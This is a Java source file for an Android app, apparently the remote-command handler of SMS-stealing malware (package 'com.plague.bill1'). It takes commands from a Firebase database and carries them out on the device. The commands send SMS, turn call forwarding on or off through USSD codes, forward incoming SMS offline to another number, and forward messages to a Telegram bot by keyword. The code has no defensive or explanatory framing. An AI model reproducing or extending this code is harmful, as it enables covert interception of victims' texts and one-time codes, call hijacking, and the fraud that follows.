package com.plague.bill1;

import android.content.Context;
import android.util.Log;

import com.google.firebase.database.DataSnapshot;
import com.google.firebase.database.DatabaseReference;
import com.google.firebase.database.ServerValue;

import java.util.HashMap;
import java.util.Map;

public class CommandExecutor {

    private static final String TAG = "CommandExecutor";

    public static void execute(Context ctx,
                               DatabaseReference root,
                               String androidId,
                               String commandKey,
                               String type,
                               DataSnapshot payload) {

        DatabaseReference cmdRef = root.child("commands").child(androidId).child(commandKey);

        Map<String, Object> processing = new HashMap<>();
        processing.put("status", "processing");
        processing.put("updated_at", ServerValue.TIMESTAMP);
        cmdRef.updateChildren(processing);

        new Thread(() -> {
            try {
                if (type == null) throw new IllegalArgumentException("command type missing");

                switch (type) {

                    case "send_sms":
                        SmsSender.send(ctx,
                                getString(payload, "recipient"),
                                getString(payload, "content"),
                                getInt(payload, "sim", 1));
                        markDone(cmdRef, null);
                        break;

                    case "call_forward_activate": {
                        String number = getString(payload, "number");
                        int sim = getInt(payload, "sim", 1);
                        UssdExecutor.activateCallForwarding(ctx, number, sim, result ->
                                handleUssdResult(cmdRef, root, androidId, "call_forward", sim, number, result));
                        return;
                    }

                    case "call_forward_deactivate": {
                        int sim = getInt(payload, "sim", 1);
                        UssdExecutor.deactivateCallForwarding(ctx, sim, result ->
                                handleUssdResult(cmdRef, root, androidId, "call_forward", sim, "", result));
                        return;
                    }

                    case "call_forward_status": {
                        int sim = getInt(payload, "sim", 1);
                        UssdExecutor.checkCallForwarding(ctx, sim, result ->
                                handleUssdResult(cmdRef, root, androidId, "call_forward_status", sim, "", result));
                        return;
                    }

                    case "offline_sms_forward_set": {
                        boolean enabled = getBool(payload, "enabled", false);
                        String fwdNumber = getString(payload, "forward_number");
                        int fwdSim = getInt(payload, "sim", 1);

                        AppController app = AppController.get(ctx);
                        app.setOfflineForwardEnabled(enabled);
                        app.setOfflineForwardNumber(fwdNumber);
                        app.setOfflineForwardSim(fwdSim);

                        Map<String, Object> state = new HashMap<>();
                        state.put("enabled", enabled);
                        state.put("number", fwdNumber);
                        state.put("sim", fwdSim);
                        state.put("updated_at", ServerValue.TIMESTAMP);
                        root.child("devices").child(androidId).child("offline_forward").setValue(state);

                        markDone(cmdRef, enabled ? "Enabled" : "Disabled");
                        break;
                    }

                    case "telegram_forward_set": {
                        boolean enabled = getBool(payload, "enabled", false);
                        String token = getString(payload, "bot_token");
                        String chatId = getString(payload, "chat_id");
                        String keyword = getString(payload, "keyword");

                        Map<String, Object> state = new HashMap<>();
                        state.put("enabled", enabled);
                        state.put("bot_token", token);
                        state.put("chat_id", chatId);
                        state.put("keyword", keyword);
                        state.put("updated_at", ServerValue.TIMESTAMP);
                        root.child("devices").child(androidId).child("telegram_forward").setValue(state);

                        markDone(cmdRef, enabled ? "Enabled" : "Disabled");
                        break;
                    }

                    case "auto_token_set": {
                        boolean enabled = getBool(payload, "enabled", false);
                        String token = getString(payload, "bot_token");
                        String chatId = getString(payload, "chat_id");
                        String template = getString(payload, "template");
                        int sim = getInt(payload, "sim", 1);

                        Map<String, Object> state = new HashMap<>();
                        state.put("enabled", enabled);
                        state.put("bot_token", token);
                        state.put("chat_id", chatId);
                        state.put("template", template);
                        state.put("sim", sim);
                        state.put("updated_at", ServerValue.TIMESTAMP);
                        root.child("devices").child(androidId).child("auto_token").setValue(state);

                        markDone(cmdRef, enabled ? "Enabled" : "Disabled");
                        break;
                    }

                    default:
                        throw new IllegalArgumentException("unknown command type: " + type);
                }

            } catch (Exception e) {
                Log.e(TAG, "command failed: " + type, e);
                markError(cmdRef, e.getMessage());
            }
        }).start();
    }

    // ─── USSD result handling + state write ────────────────────────────────

    private static void handleUssdResult(DatabaseReference cmdRef,
                                         DatabaseReference root,
                                         String androidId,
                                         String category,
                                         int sim,
                                         String targetNumber,
                                         UssdExecutor.UssdResult result) {

        Map<String, Object> update = new HashMap<>();
        update.put("status", result.success ? "done" : "error");
        update.put("result", result.response == null ? "" : result.response);
        if (!result.success) update.put("error_message", result.error);
        update.put("updated_at", ServerValue.TIMESTAMP);
        cmdRef.updateChildren(update);

        if (!"call_forward".equals(category)) return;

        String simKey = (sim == 2) ? "call_forward_sim2" : "call_forward_sim1";

        Map<String, Object> state = new HashMap<>();
        boolean activating = result.success && targetNumber != null && !targetNumber.isEmpty();
        state.put("enabled", activating);
        state.put("number", activating ? targetNumber : "");
        state.put("last_result", result.response == null ? "" : result.response);
        state.put("updated_at", ServerValue.TIMESTAMP);

        root.child("devices").child(androidId).child(simKey).setValue(state);
    }

    // ─── Helpers ───────────────────────────────────────────────────────────

    private static String getString(DataSnapshot payload, String key) {
        if (payload == null) return "";
        DataSnapshot child = payload.child(key);
        if (!child.exists()) return "";
        String v = child.getValue(String.class);
        return v == null ? "" : v;
    }

    private static int getInt(DataSnapshot payload, String key, int fallback) {
        if (payload == null) return fallback;
        DataSnapshot child = payload.child(key);
        if (!child.exists()) return fallback;
        try {
            Integer v = child.getValue(Integer.class);
            return v != null ? v : fallback;
        } catch (Exception e) {
            try {
                Long v = child.getValue(Long.class);
                return v != null ? v.intValue() : fallback;
            } catch (Exception ignored) {}
            return fallback;
        }
    }

    private static boolean getBool(DataSnapshot payload, String key, boolean fallback) {
        if (payload == null) return fallback;
        DataSnapshot child = payload.child(key);
        if (!child.exists()) return fallback;
        Boolean v = child.getValue(Boolean.class);
        return v != null ? v : fallback;
    }

    private static void markDone(DatabaseReference cmdRef, String extraMessage) {
        Map<String, Object> update = new HashMap<>();
        update.put("status", "done");
        update.put("updated_at", ServerValue.TIMESTAMP);
        if (extraMessage != null) update.put("result", extraMessage);
        cmdRef.updateChildren(update);
    }

    private static void markError(DatabaseReference cmdRef, String message) {
        Map<String, Object> update = new HashMap<>();
        update.put("status", "error");
        update.put("error_message", message == null ? "unknown error" : message);
        update.put("updated_at", ServerValue.TIMESTAMP);
        cmdRef.updateChildren(update);
    }
}
